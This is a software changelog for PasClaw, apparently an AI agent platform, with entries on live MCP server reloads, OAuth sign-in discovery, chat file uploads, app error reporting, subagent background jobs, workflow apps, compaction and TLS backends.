- **2026-12-08** — Adding, changing or removing an MCP server no longer needs a restart. A server added through the gateway already connected at once, but one added with `pasclaw mcp add` (in a terminal, or by the agent running it) waited for a restart, since the running gateway never learned `config.json` had changed; and a running server that was edited, turned off or removed kept running as it was started, marked **Restart to apply**, because the tool registry had no way to take a tool back. Now the gateway applies every MCP change while it runs, once no turn is running: a server added or turned on connects, one whose command, URL, arguments, environment or code mode changed starts again with its tools listed afresh, and one turned off or removed stops, its tools taken out of the registry. A change saved while a chat, subagent or cron turn runs waits, and the last turn to end applies it, so a turn never sees tools change under it. Nothing polls the file: the MCP tab, Settings and Studio apply through their save; `pasclaw mcp add`/`remove`/`install`/`auth` tell the running gateway (`POST /v1/mcp/apply`, found through `run/gateway.json`) and say whether it applied the change; a hand edit is applied by the MCP tab's Refresh, and shows **Not applied yet** until then. A call outside a turn (a workflow step) that is on a server's client when it restarts finishes there, and a connect still running for old settings throws its result away. `PUT /v1/config` answers `mcp.stopped` and `mcp.pending` beside `connected`; only `--no-mcp` still lists changes under `restart`. See [MCP → In the web UI](docs/mcp.md#in-the-web-ui). Covered by `make test-mcp-live-apply-e2e` (a real gateway: `pasclaw mcp add` while it runs, an edit under a running turn applied when it ends for an HTTP and a stdio server, off and on, `pasclaw mcp remove` and adding it back, a hand edit left alone until `POST /v1/mcp/apply`) and `make test-webui-mcp-e2e` (an edit in the MCP tab connects again, Remove stops the server).
- **2026-12-08** — Code mode on Windows: a long tool result comes back, text outside ASCII gets through, and `pasclaw __tool` takes JSON on its command line. An agent using Pulado (a code-mode MCP server) reaches it only from an `execute_code` script, and on Windows that still failed three ways after the PowerShell `tool` helper started piping its JSON (#693). A reply over 16 KB (one JSON line, as a long list is) died with Indy's "Max line length exceeded", so the agent's listing of Pulado's tools came back empty; requests and replies may now be up to 64 MB. Arguments or results with text outside ASCII gave "empty response from server"; the channel now carries UTF-8 both ways. On Linux, a result printed under `LC_ALL=C` had every such character turned to `?`; it is now written as UTF-8 whatever the locale. `--args-stdin` skips a byte order mark, which the JSON parser refused, and on Windows reads the handle `GetStdHandle` gives: under Wine, the one it used read nothing from a pipe, so the call went out with empty arguments. And JSON on the command line never arrived whole: Delphi's `ParamStr` treats every `"` as a quote toggle and drops it, so `'{\"limit\":2}'` from PowerShell arrived as `{\limit\:2}`. Now `pasclaw.exe` reads its command line by the C runtime's rules (`\"` is a quote, as CommandLineToArgvW, Python, Node and PowerShell 7 expect), and quotes a child's arguments the same way (`QuoteArg` left the backslashes before a closing quote single, so `"C:\a b\"` came back as `C:\a b"`). `__tool` also reads its arguments from a file (`@args.json`, `--args-file`; UTF-8, or UTF-16 as Windows PowerShell 5.1's `>` writes it), and names that and `--args-stdin` when the JSON does not parse; the PowerShell `tool` function passes `'@args.json'` through rather than piping it as JSON. A tool call no longer prints `[info] config: profile ... applied`. See [Tools → Tool-RPC callback](docs/tools.md#tool-rpc-callback-tool--pasclaw-__tool). Covered by `make test-tool-rpc`: the C runtime's documented command-line cases, every awkward argument through `QuoteArg` and back, and the real `pasclaw __tool` with a 100 KB reply, a 40 KB request, each argument form, UTF-16, text outside ASCII on the command line and on standard input, the hint and no log lines. It also passes with the Windows `PasClaw.exe` under Wine as the child; with the old `ParamStr` reading put back, it fails exactly as Windows did (`args is not valid JSON: {\q\:\héllo`).
- **2026-12-07** — A sign-in no longer stops at a metadata address that answers 200 with a page that is not JSON. Since the previous entry, discovery tries several addresses in turn, but on the Linux build a 200 carrying HTML (a site's catch-all route, an app's index page) raised out of the JSON parser instead of counting as a miss, so the addresses after it were never tried and the sign-in failed. Those replies are now passed over like a 404, in the protected-resource and the authorization-server lookups; the stored token file, the registration reply and the token reply are read the same way, so a garbled one gives its error message instead of an exception. Covered by `make test-mcp-signin-e2e`: the fake's pointer for one server, and its authorization server's RFC 8414 address, now answer with HTML first.
- **2026-12-07** — Signing in to Pulado from the web UI works. It failed at once with "Couldn't start the sign-in to “Pulado”: protected-resource discovery returned HTTP 406 at https://www.pulado.com/.well-known/oauth-protected-resource/mcp": Pulado refuses the path-scoped metadata address (406) and publishes its metadata at the origin, naming that address in its 401 (`WWW-Authenticate: Bearer realm="mcp", resource_metadata="https://www.pulado.com/.well-known/oauth-protected-resource"`), and PasClaw moved past a failed address only on a 404. Now a sign-in asks the server first (an `initialize` without a token) and follows the `resource_metadata` of its 401 (RFC 9728 §5.1), then tries the path-scoped and origin well-known addresses, moving on from any that fail — a 4xx, a page that is not JSON, a document without `authorization_servers`, no answer; when none works the error lists every address and what it got. The authorization server's metadata is looked for the same way: RFC 8414's address (the well-known between host and issuer path), the issuer with it appended (what PasClaw used before), then OpenID Connect's two. And a 401 now reads as a sign-in whatever its body: Pulado's `{"error":"unauthorized"}` was taken for a JSON-RPC reply, so the MCP tab said "initialize: response has no result"; the version probe's identical 401 is no longer repeated after it. See [MCP → Authorization](docs/mcp.md#authorization-oauth). Covered by `make test-mcp-signin-e2e` (the fake now has Pulado's shape, a server whose 401 points to an address of its own, and one that points nowhere) and `make test-mcp-client` (the challenge parser and both address lists).
- **2026-12-07** — Signing in to an MCP server that uses OAuth works from the web UI, both desktops and the agent, as it does in Claude and ChatGPT — no terminal. A server added by its URL (Pulado, say: a Supabase OAuth server behind https://www.pulado.com/mcp) answered 401, and the only way in was `pasclaw mcp auth` in a terminal; the web UI said to run it, and the agent, with none of the server's tools, could only say it did not know the server. Now **Add server** in the MCP tab opens a tab as you click and sends it to the server's login page when the first connect asks for one; a waiting server shows **Needs sign-in** with **Sign in**. Both desktops list waiting servers in **Needs you** with **Sign in** (a new tab on the web desktop, the system browser on the FMX one). A chat's system text names servers waiting for a sign-in, and the new `mcp_sign_in` tool gives the agent the login link to hand you. Your browser comes back to the gateway's loopback redirect; the gateway stores the tokens and connects the server again, so its tools load without a restart. A browser on another computer pastes the address it ended on into the MCP tab instead. New routes: `POST /v1/mcp/auth`, `GET /v1/mcp/auth`, `POST /v1/mcp/auth/redirect`, `POST /v1/mcp/reconnect`; `GET /v1/mcp` gains `needs_auth` and `sign_in`, `GET /v1/needs-you` gains `sign_ins`. The OAuth flow is now steps a gateway can drive (`TOAuthSignIn`); `pasclaw mcp auth` runs the same steps, unchanged.
- **2026-12-05** — The FMX desktop's chat windows take files, as the web chats do — a project's chat, the one beside an app included. **Attach** opens a file dialog (several at once), or drop files from Explorer on the window; each waits as a chip above the box (a badge with its type's letters, its name, lines or size and type, ×). A text file up to 256 KB goes into the message inline; anything else uploads into the workspace (`uploads/desktop-<project>/`) at once, its chip counting the percent, and the message names the path. Send waits for an upload and stays off while a chip says it failed (over 64 MB, say). The transcript shows a turn's files as cards, with **View** for a text file's contents. The message is the web chats' to the byte: the new `PasClaw.Client.Attach` unit is chat-attach.js's message half in Pascal, and `make test-client-attach` runs both on the same 4,000-odd cases (sizes, types, the text sniff, invalid UTF-8 read the way a browser reads it, the blocks, a stored turn read back, the inline-or-upload choice for real files) and fails on a difference — so a turn sent from either desktop shows as cards in the other. The client library gains `UploadChatFile` (streamed from disk, with progress and cancel). And the gateway no longer refuses some of several files sent into a new chat together: each upload made the chat's folder, and all but the first failed with "could not create uploads/<chat>" — the web chats hit this too.
- **2026-12-05** — Chats attach files properly, in the web UI and now on the desktop. The web UI's chat read every attached file as text, so a video went into the message as binary garbage and the transcript showed it; the desktop's chats could not attach files at all. Now the paperclip, a file dropped on the chat or a pasted one (a screenshot) puts it on the composer as a chip: its type's icon, or a small thumbnail for an image (a video or audio file gets an icon, never a player), its name, size and type, and remove. A text file (by type or extension, with its first 8 KB checked for NUL bytes and invalid UTF-8) of up to 256 KB is sent inline in a fence; anything else — an image, a video, a PDF, an archive, a text file too big to inline — is uploaded by a new route, `POST /v1/uploads`, into the workspace at `uploads/<chat>/<name>`, and the message names that path (`Attached file: uploads/<chat>/clip.mp4 (video/mp4, 12.3 MB) -- saved in the workspace at that path`) so the agent reaches it with its file and shell tools. The route keeps the name and the chat to one plain path segment each, writes only inside the workspace (symlinks resolved), never overwrites (`clip-2.mp4`) and caps a file at 64 MB; a failed upload keeps the message back with its chip saying why. The transcript shows a turn's files as cards (**View** for a text file's contents, **Download** for an uploaded one), live and in a reloaded chat, and a chat that opened with files is titled by what was typed. The desktop's project chats and **Ask** window have the same button, drop and paste: one copy of the logic, `src/pkg/gateway/chat-attach.js`, written into both pages by `scripts/gen-chat-attach.py`. The FireMonkey desktop's chats still cannot attach. See [Gateway → Embedded web UI](docs/gateway.md#embedded-web-ui) and [Desktop → How chats render](docs/desktop.md#how-chats-render). Covered by `make test-chat-uploads`, `make test-session-endpoints`, `make test-chat-attach` (the message format, in node), `make lint-chat-attach` and `make test-webui-attach-e2e` (both pages in headless Chromium, with a fake provider).
- **2026-12-05** — What a running app throws reaches the agent building it. An html app's uncaught exceptions, rejected promises, `console.error` calls and scripts that fail to load are reported by its SDK with the file and line (`game.js:901:14`) and the top of the stack: a framed app's through the web desktop or the web UI's App pane, a standalone one's (the FMX desktop's app windows) straight to the gateway, `POST /v1/apps/<p>/errors`. The gateway keeps the current load's (a reload starts the list again; repeats are counted, not resent). A project chat (`desktop-<p>`) carries them in its system prompt while there are any, and the `project` tool's new `action="errors"` reads them from any chat. Before, the model fixing an app got only the user's symptom: asked why a WebGPU game's keys did nothing, it read and edited the key handling while the game threw `this.hud.triggerPainFlash is not a function` at the player's first hit and stopped its loop. With the error in its prompt the same fix took three model calls instead of nine. An html app's pages are served with the SDK added when they do not include it, so every app reports. App frames also get `allow-pointer-lock`, so a game's mouse-look works in the desktop. See [Desktop → Runtime errors](docs/desktop.md#runtime-errors). Covered by `make test-desktop-routes` (the route, the load reset, counts, the prompt note, the tool action, the SDK injection), `make test-app-errors-e2e` (headless Chromium: standalone and framed reports, a project chat's prompt) and `make test-webui-app-builder-e2e` (the App pane).
- **2026-12-05** — `pasclaw serve` on a port that is taken says so in one line and exits 1, as `pasclaw gateway` does: `cannot listen on 127.0.0.1:8088: Could not bind socket.` It raised an unhandled exception instead — on Windows the bare "Exception EIdCouldNotBindSocket in module PasClaw.exe" — and the exit cut off the MCP servers still connecting, so the log also said `mcp[replicate] loader crashed: Access violation`, which sent the reader to the MCP server. Both commands now add who has the port when this home's run file says a PasClaw is serving there ("PasClaw (pid 1234) is already serving on this port"), and a connect cut off by shutdown is logged at debug level, not as a loader crash. Covered by `make test-gateway-listen-fail`, which now runs `serve` too.
- **2026-12-05** — A turn in flight says what it is doing, everywhere a chat runs. Under the reply in the web UI, the web desktop, Studio and the FMX desktop, three pulsing dots and "Thinking…" (or "Running <tool>…" while a call has no result yet) stay for as long as the turn runs, with the seconds so far; until now the dots showed only until the first word, or not at all, and a long tool call looked like a stalled chat. The FMX desktop's Research window shows the line too, as "Researching…", for the minutes research takes. Above that line the turn's checklist is pinned while it has an open step, the way Claude Code shows its todos: the agent's latest `todo_write` list as "Tasks 2/5", the done steps ticked, the current one marked. Studio's chat also stays quick in long sessions: a reply streaming in rebuilds only its own row instead of the whole transcript, chunks that arrive faster than they can be drawn are drawn once, and only the most recent 30 turns are drawn, with "Show 30 earlier turns" above them; and Send now works on the first click after typing.
- **2026-12-05** — The web desktop shows the FMX desktop's project icons. A project's desktop icon, its row in Projects and its suite chip get the drawing the FireMonkey client gives it — Mail an envelope, Calendar a calendar, "Family Recipes" a pot, 22 in all — picked the same way: the icon hint when it names a drawing, else a word in the name or title, else the hint's generic drawing, else an app or a folder. Before, every project was an app or a folder. The paths, palette and word table are generated into `desktop.html` from `desktop/uDesktopGlyphs.pas` by `scripts/gen-desktop-icons.py`, and each icon names its drawing in `data-glyph`. See [Desktop → Project icons](docs/desktop.md#project-icons). Checked by `make lint-desktop-icons` (part of `make test-desktop`) and `make test-desktop-style-e2e`.
- **2026-12-04** — Studio's chat has the web UI's Details column. Context and Parameters were panels that dropped down over the transcript; they now sit in a column at the chat's right, as in the web UI: the context as a bar with a block per part in the web's colours, a tick where compaction starts and a legend with each part's count and share, and the parameters (system prompt, preset, temperature, max tokens) stacked beneath. The toolbar's **Context** and **Params** buttons open each section, and the conversation narrows beside the column. Every page had a polish pass too: sub-tabs are flat text with the accent underline, lists draw no frame inside their panel, list rows are open with a hairline under each, labels made under the dark theme take their light twins (the light book's label ink was a pale grey), a clicked header tab no longer keeps a focus glow, the status pill starts each page from the connection, and MCP and Workflow print their empty state once. See [Studio UI plan → Web look](docs/studio-ui-plan.md#web-look-2026-12).
- **2026-12-04** — Studio has the web UI's look. The palette is the web's, value for value, dark and light: `PasclawDark.style` and the Pascal tokens take `webui.html`'s `:root`, and `scripts/retone-light.py` now retones the light book onto `html.lite` (cool greys, the web's blue) instead of the warm paper it had. The header is the web's app bar: the **PasClaw** logo, the tabs as flat text with an accent underline (the tab control's own strip is gone), and the status as a pill with a dot for the connection. The sessions column sits on the web's surface with plain rows and a quiet active row. Replies read at 15px (the scale moves up a step everywhere else), the user's turn is a rounded bubble as wide as what was said, the per-turn "turn 3/8 · Copy" strip became a copy button that shows on hover, and a tool use is one card, `name(args)` with a dot, instead of a call card, a result card and the stream's `⏺` lines repeated in the text. The composer is one rounded card holding the message, its bar and a filled **Send**, its border the accent while it has the focus. Buttons are flat (the gradient also hid their hover). See [Studio UI plan → Web look](docs/studio-ui-plan.md#web-look-2026-12). Checked by `make lint-studio` (the icon generator and both books agree, the light book is a fixed point of the retone).
- **2026-12-03** — Send a running subagent to the background. While a chat turn waits on a `spawn`, a bar under the reply names the subagent and offers **Send to background**: the turn stops waiting and carries on (the model is told the subagent is still at work as job `bg-…` and that its result will come), the subagent runs on as a background job, and when it is done the chat carries on by itself with its result, or the turn still running gets it at its next step. Where the background tools are registered (the gateway, `serve`, `pasclaw agent`), `spawn` now runs as a job its turn waits on: same call, same result, listed **in its turn** on the Background tab, which can send it too. `POST /v1/background/detach` (`{"session"}`) and `POST /v1/background/<handle>/detach` do it over HTTP; a waiting spawn takes no background slot, and sending one is refused at `background_jobs_max`. Stopping the turn now stops the subagent it waits on. The FMX desktop's chats and Studio's composer have the button too (beside **Stop**, while the turn waits on a subagent; Studio's Background tab can send it from a job's detail), and so does the TUI: **Ctrl-G**, or `/bg` in the FPC build's line REPL. Each carries on the chat by itself when the job is done. A subagent's tools also run as the agent that started it and in its workspace pin, for `spawn_background` too: a team agent's background subagent used to write outside the agent's lane. See [Tools → spawn](docs/tools.md#spawnagent-prompt-synchronous) and [Gateway → /v1/background](docs/gateway.md#v1background--background-jobs). Covered by `make test-subagent-bg`, `make test-background-view`, `make test-client-api` (the desktop's client calls), `make test-webui-background-e2e` (a fake model: Send to background, the turn ending, the chat carrying on with the result, in headless Chromium) and `make test-tui-bg-e2e` (the same through `/bg` in a pty).
- **2026-12-03** — Make a workflow an app. **Make app** in the Workflow editor, `pasclaw workflow app <id> [--kind html|python|fpc|delphi] [--project NAME]` or `POST /v1/workflows/<id>/app` makes a new project (a taken name gets `-2`, `-3`, ...) whose app runs the workflow, opened on the desktop like any other app (`/desktop?open=<project>`; open desktops are told). `html`, the default, is a self-contained page with a form for the workflow's inputs whose Run calls a new app action, `workflow`: it runs only the workflow the app's own `app.json` names, as saved now (edit the workflow and the app follows, no re-export), through the same gates as the gateway's run route, bounded at 10 minutes and one run at a time; nothing in the request can name another workflow or send steps. `python` is the Python export plus a `main.py` that serves the same form on `{port}`, with `permissions.network` and `permissions.env` (key names only) declared from what the workflow needs. `fpc` and `delphi` are the Object Pascal export built against PasClaw's source tree (`PASCLAW_SRC`, else the checkout the binary was built in), its inputs in `inputs.json` — read with the new `--inputs-file`, which `pasclaw workflow run` takes too. No key is written into any app. The app SDK now waits up to 15 minutes for an action's answer instead of 10 s. See [Workflows → Make it an app](docs/workflows.md#make-it-an-app) and [Desktop → Apps made from a workflow](docs/desktop.md#apps-made-from-a-workflow). Covered by `make test-workflow-app`, `make test-workflow-app-e2e` (a fake provider: the action, a python app the gateway runs, an fpc app it builds) and `make test-webui-workflow-app-e2e` (Make app to a run on the desktop, in headless Chromium).
- **2026-12-03** — An MCP host can ask PasClaw's agent a question and get its answer back. The gateway's `/mcp` (`pasclaw gateway`, `pasclaw serve`, and the `--mcp-port` listener) now offers an `ask_agent` tool by default: the question runs a full turn, with the agent's tools, memory, workspace and `AGENTS.md` rules, and the agent's final answer is the result. `session` continues an earlier conversation (they live in `mcp-*` sessions), `agent` asks a standing agent by name, `timeout_sec` (default 120, at most 600) bounds the wait. `--no-mcp-ask-agent`, or `gateway.mcp_ask_agent: false` in `config.json`, turns it off. It reaches exactly what `/v1/chat/completions` already reaches, behind the same gate, so it needs no protection of its own: protect the gateway with a token, or keep it on loopback. It is separate from `--mcp-allow-write`, which stays off: the turn can write and run things, but through the operator's permission rules, so an `ask` rule goes to the desktop if one is watching and is refused at once if not. A call that runs out of time is a tool error, and the turn stops at its next step. `pasclaw mcp stdio` does not offer it. See [MCP → ask_agent](docs/mcp.md#ask_agent-asking-pasclaws-agent). Covered by `make test-mcp-server` and `make test-mcp-ask-agent-e2e` (the real gateway and a scripted model).
- **2026-12-02** — The desktop (`/desktop`) has the web UI's look, and opens in it. A new style, **PasClaw**, carries the web UI's design tokens value for value, with its font, corner radii, flat bordered panels and buttons, menus, list rows, tool cards and code blocks, in a dark and a light theme, and it is now the default; the 27 retro styles follow it in Display Properties. Light or dark follows the web UI's rule and setting (`pasclaw.theme.v1`): the choice made with the web UI's theme button or the desktop's new **Appearance** row in Display Properties (Match the system, Light, Dark), else the OS setting, live. A change in either page shows in the other at once; the web UI now also follows the setting when another page changes it, so the Agent Console window keeps up. A style is saved only when it is picked (`pasclaw.desktop.style.v2`). A pick made before is kept, except a saved Synthwave: that was the old default, which the desktop saved for every browser that opened it. The style is web-only; the FireMonkey client keeps the retro styles. See [Desktop → Styles](docs/desktop.md#styles). Covered by `make test-desktop-style-e2e`.
- **2026-12-02** — A free-tier Gemini key works out of the box, and a rate limit's retry waits as long as the provider asks. Google Search grounding is on by default for Gemini, and a free-tier key has none: Gemini refused every grounded request from it with a 429 naming no quota, PasClaw retried twice and gave up, and the key could not chat until the operator found `gemini_server_tools.google_search`. Now a request with `google_search` that is refused that way is sent once more without it; if that one goes through, the key is remembered for the process and later requests go without from the start (said once in the log; the web page path stops counting on native grounding for it). And the same-provider retry on 408/429/5xx waited 750 ms then 1.5 s whatever the provider said, so both tries landed inside a per-minute limit. It now waits what the provider asks when that is longer: Gemini's `RetryInfo.retryDelay`, or a `Retry-After` / `retry-after-ms` header (OpenAI and Anthropic). A wait longer than `provider_retry_max_wait_ms` (default 60000) — a daily quota asks for hours — gets no retry, so the fallback walk or the error comes at once; and Stop ends the wait. See [Providers → Retries](docs/providers.md#retries). Covered by `make test-gemini-free-key`, `make test-provider-retry` and `make test-gemini-free-key-e2e` (the real gateway and a fake Gemini answering with the refusals a free-tier key gets).
- **2026-12-01** — The compaction trigger counts what each call sends, as the Context panel does: the tool definitions and each tool call's arguments as well as the system prompt and message text. Before, the trigger left out the tool definitions (a few thousand tokens on every call) and tool-call arguments (a written file's whole text), so the panel could read 102% of the compaction point on a conversation that had not compacted, and near a model's window the call could be larger than the trigger thought. Both now use one pair of estimators (`ToolDefTokens`, `MessageTokens`), and `/v1/context`'s `compaction.counted_tokens` is its `total_tokens` less the turn clock. Covered by `make test-context-usage`, `make test-context-usage-e2e` and `make test-compact-window`.
- **2026-12-01** — A compacted conversation's earlier turns can be looked up instead of guessed. `session_search` now indexes each session's record, the transcript log `<id>.log.jsonl` that compaction never touches, one row per message. A hit names the message's number and the `session_read` call that opens it, and `session_read` reads the same record with the same numbering, so a summarised-away turn is found and read word for word. The compaction summary ends with a pointer to the record, naming the conversation's id, written fresh each time and never fed to the summariser. After a compaction, and on any later turn of a compacted conversation, `session_search` and `session_read` are loaded instead of waiting behind `tool_search`. A server-held gateway conversation (`session_context`) now carries its compaction summary into the next turn's prompt. Before, only the working-state snapshot came back, and the summary was saved but never read again. See [Sessions → Compaction](docs/sessions.md#compaction). Covered by `make test-session-search`, `make test-compact` and `make test-compacted-recall-e2e` (a real gateway and a scripted model: a fact from a compacted-away turn is found by search and read, in a turn that doesn't compact and again after a restart).
- **2026-12-01** — Compaction follows the model's context window. The threshold was a fixed 80K — 40% of a 200K window, and more than an 8K or 32K local model holds. `compaction.threshold_tokens` now defaults to `0`: the window less a fifth (at least 16K, at most half) — 200K → 160K, 128K → 102.4K, 1M → 800K, 32K → 16K, 8K → 4K — the fifth because the trigger counts chars/4, which runs low on code and JSON, and leaves out the tool schemas. The window is `context_window` in the config, else what an overflow refusal stated for the model (remembered for the process; the limit the server enforces, so it beats a bigger config value), else the provider's cached model list (Gemini, OpenRouter, Together, Groq, Mistral, vLLM and Anthropic lists give it, and the cache now keeps it), else 80K as before. A threshold that is set is used as given. Retention is capped at half the threshold, and the summariser's input cap follows its model's window, so a big window's older history is summarised whole. The Context panel reports the threshold the loop uses and where the window came from (`provider`, `learned`). See [Sessions → Compaction](docs/sessions.md#compaction). Covered by `make test-compact`, `make test-compact-window`, `make test-model-discovery` and `make test-context-usage-e2e`.
- **2026-12-01** — The nightly maintenance pass runs on its own. It used to run only from `pasclaw maintain` or an `@maintain` cron entry, so in practice it did not run. Now `pasclaw gateway` runs it once a day at `maintenance.at` (local `HH:MM`, default `03:00`): in the active workspace, and in any other workspace that had a session in the last day. A gateway that was off at that time runs it at its first check after, and never twice in a day (the day is recorded in `<workspace>/cron/maintain.last` before the pass starts). `maintenance.auto: false` turns it off, an `@maintain` cron entry takes the schedule over for its workspace, and both settings are in the web UI's Settings → Maintenance pass and apply without a restart. Review and backup stay off unless configured. See [Maintenance → When it runs](docs/maintenance.md#when-it-runs). Covered by `make test-maintain` and `make test-memory-tiers`.
- **2026-12-01** — The `project` tool costs about 270 tokens per model call instead of about 1,000. It is in every chat's tool list, so its description is now a few lines and its schema names the app fields bare; the app rules (the kinds, every field, the sandboxed frame and its one-origin CSP, `pasclaw.js`, a process app's permissions) come back from the tool when they are needed: `action="app"` with only `name` answers with them and writes nothing (the description asks for this call before a new app), a `create` adds them, and a new app's first write adds them as `"rules"` for a conversation that skipped that call. A conversation is sent them once. The first request of a web UI chat drops from about 6.8k to 6.1k tokens, `pasclaw agent`'s from 7.3k to 6.6k. See [Making an app from any chat](docs/desktop.md#making-an-app-from-any-chat). Covered by `make test-project-app` and `make test-app-link-e2e`.
- **2026-11-30** — The web UI's App pane starts an app only when it is safe to. A heavy app -- a WebGPU game -- can take the tab down, and a pane that frames the app on every load kept it down across reloads. **Start automatically**, a switch under the app remembered per project in the browser, is on by default; off, the pane shows the app's name and **Start** instead of the frame, and the agent's live changes reload only an app that was started. And a crash guard: just before the pane frames an app it records it as starting, and clears that once the page has stayed up and drawing for 8 s after the frame loaded; a page that loads to find the record for the app it is about to show -- the last one died or was reloaded while that app was starting -- shows **Start** and says so instead of starting it again. Process apps keep their explicit **Run**. See [Gateway → Embedded web UI](docs/gateway.md#embedded-web-ui). Covered by `make test-webui-app-builder-e2e`.
- **2026-11-29** — Apps from any chat. The `project` tool, now in every chat's tool list, gains `action="app"`: `name`, `kind`, `files` (relative path to full text), `entry`, `title`, `window`, `icon`, `run`, `build` and `permissions` write a project's app into `projects/<name>/app/` and merge its `app.json` (send one file or one field and the rest stays), making the project when it does not exist; paths that leave the folder (`..`, absolute, a drive letter, a symbolic link inside it), an unknown kind, a new app with no kind and a missing entry are refused with nothing written, and the answer is the app's state as `GET /v1/apps/<p>` reports it. The rules an app author needs (the kinds, the sandboxed frame and its one-origin CSP, `pasclaw.js`'s `getJSON` / `setJSON`, a process app's declared permissions and consent) are one text in the tool's description and in the desktop's Run Task prompt. A conversation whose agent creates a project, writes its app, or writes into its `app/` folder with the file tools is **linked** to it: `GET /v1/sessions` and `/v1/sessions/<id>` report `"project"`, and the desktop feed carries `session-project` and `app-updated` (the desktop reloads an open window of the app on it); `GET /v1/desktop/events?passive=1` reads the feed without counting as a desktop. In the web UI the right column's **App** pane follows the link: **Building…** until the app exists, then the app, reloaded live as the agent writes; **New app** (the column's head, the App pane's head, the empty chat) takes a name and an idea in a form in the page, makes the project, opens its conversation `desktop-<slug>` and sends the idea, so the agent builds it beside the chat; **Projects** opens any project's conversation; a reopened chat -- a project conversation, an ordinary one, or one from the CLI or the desktop -- rebuilds its tool cards from the stored transcript, whose calls and tool turns `GET /v1/sessions/<id>` carries with the `line` the stream showed for each; and a process app gets the desktop's Run window in the pane: where it runs, its command, declared network and env, **Run** with the exact command from the gateway's 409 and the permissions confirmed in the pane, **Stop**, **Open** (its page in the pane's frame) and the run log. The `task` and `rule` tools still ask outside a standing agent. See [Making an app from any chat](docs/desktop.md#making-an-app-from-any-chat) and [Gateway → Conversations linked to projects](docs/gateway.md#conversations-linked-to-projects). Covered by `make test-project-app`, `make test-app-link-e2e` and `make test-webui-app-builder-e2e`.
- **2026-11-29** — HTTPS on Linux distributions that ship only OpenSSL 3 ([issue #605](https://github.com/FMXExpress/PasClaw/issues/605)). The vendored Indy's TLS handler takes OpenSSL 1.0.2 and earlier, so a Linux FPC build now picks a TLS backend at the first HTTPS request, once per process: the system's **OpenSSL 3 or 4** through [TaurusTLS](https://github.com/JPeterMugaas/TaurusTLS) (an Indy TLS handler; `make get-taurustls` fetches it, pinned, into `vendor/TaurusTLS`), else an **OpenSSL 1.0.2** pair next to the binary or in `PASCLAW_OPENSSL_DIR` through Indy's own handler (what the release archives and `make openssl-1.0` provide), else the system's **libcurl** (`libcurl.so.4`, opened at run time — no link-time dependency) for everything that goes through `PasClaw.Providers.HTTP`: provider calls with SSE still streaming, MCP over HTTP, `web_fetch` with its redirect guard on every hop, downloads. `PASCLAW_TLS` names the backends to try and their order (default `openssl3,openssl10,curl`). On OpenSSL 3 and libcurl the server's certificate and host name are checked against the system's CA store (TLS 1.2 or 1.3); `PASCLAW_CA_FILE` / `SSL_CERT_FILE` names a PEM to trust instead, `PASCLAW_TLS_INSECURE=1` turns the checks off; the 1.0.2 path is unchanged (TLS 1.2, unchecked). The relay worker, `agent --attach`'s client and the email / IMAP connections take TaurusTLS or the 1.0.2 handler through the same choice (`NewTLSClientIOHandler`), and say why when neither loads. When none loads, the message lists what each backend answered and how to get any of them. `pasclaw memory provision`'s downloads (sqlite-vec, ONNX Runtime, the embedding model) moved off FPC's `fphttpclient`, whose OpenSSL loader failed on OpenSSL 3 ("Could not initialize OpenSSL library"), onto PasClaw's HTTP layer (`PasClaw.Net.Download`): same TLS, same proxy rules, and a download whose body is cut off fails and leaves no file (FreePascalOS's `fphttpclient` shim is gone with it). `pasclaw doctor` reports the backend in use and its library version (a `tls` check); onboarding's model list says why a fetch failed instead of `→ -1`. Windows, macOS, Delphi (Linux64 too), DOS, XP and FreePascalOS builds are unchanged. `make test-tls-chain` (in `make test`) runs each backend against a local HTTPS server with a CA made for the run. TaurusTLS is used under its Modified BSD licence (notice in the README's License section). See `docs/security.md#tls` and `docs/troubleshooting.md`.
- **2026-11-28** — `pasclaw gateway` on FreePascalOS: its HTTP API, the web UI and SSE, served from inside the system to a browser outside it. Indy gets a socket stack for FreePascalOS, `IdStackFreePascalOS` (`src/fpos/indy`, on `make fpos`'s unit path ahead of `vendor/Indy` and on no other build's): a `TIdStackBSDBase` over libsystem's `Sys.Sockets` and `Sys.HostNames`, registered with Indy's `SetStackClass`, with readiness through the system's `WaitForSocket` / `WaitForHandles`; and copies of `IdStackConsts`, `IdStack`, `IdGlobal` and `IdGlobalProtocols` with `{$IFDEF FREEPASCALOS}` branches where they had none for a system that is neither Unix nor Windows (socket constants, ticks, sleep, text encodings without iconv; and Indy's `TextIsSame` comparing bytes, since FreePascalOS's `AnsiCompareText` collates by the Unicode algorithm and treats `'.'` and `' '` as equal, which broke the HTTP request line). The web UI is embedded as on every build: the resource object the compiler makes is now linked. With Indy working, `serve`, `agent --attach`, `relay` (to `http://` gateways), `bridge --listen`, `execute_code`'s `pasclaw __tool` callback and the LINE / WhatsApp webhooks come back on FreePascalOS; `tui` (a Unix terminal), the email channel and IMAP (OpenSSL) stay out and say so. The binary grows from 9.9 MB to 14.5 MB. `make test-fpos-qemu` now also starts `pasclaw gateway --addr 0.0.0.0` inside FreePascalOS with a token and asks it from the host through a port QEMU forwards: `/v1/health`, the web UI byte for byte, `/v1/config` with its secrets masked, 401 without the token, `/v1/chat` answered by the fake model, `/v1/chat/completions` streaming a tool call to the host before the model answers, the `/v1/logs` and `/v1/desktop/events` feeds, `/v1/background`, the web UI in headless Chromium sending a chat message, and `agent --attach` inside the system. See `docs/freepascalos.md`.
- **2026-11-28** — The web UI's Workflow tab: a step's arguments as a form, and what a run made, shown. A step that calls an MCP or built-in tool gets one field per property of the tool's input schema (text or a textarea, a number, a checkbox, a select for an `enum`, a list for an array of scalars, a fieldset for a nested object, JSON for anything deeper), with required properties marked, the description as a hint and the default as the placeholder; a field holding a `{{template}}` is text whatever its type and is saved as typed. The JSON stays behind a toggle and follows the form both ways; invalid JSON shows its error without wiping the form. A Replicate model's inputs use the same form. After a run, images, videos and audio in a step's result (Replicate's `output`, any URL field, `data:` URIs) show in the results, as a thumbnail on the step's card and on the Outputs box, and large in a lightbox; clicking the Outputs box shows each output's value, clicking a step its result. JSON results are pretty-printed with collapsible sections and a prediction's status, model and predict time above them; text renders as markdown. Only http(s) and `data:` media URLs are used, with no referrer; `javascript:` stays text. `POST /v1/workflows/<id>/run` now also answers `outputs` (and `output_errors`). Covered by `make test-webui-workflow-media-e2e`.
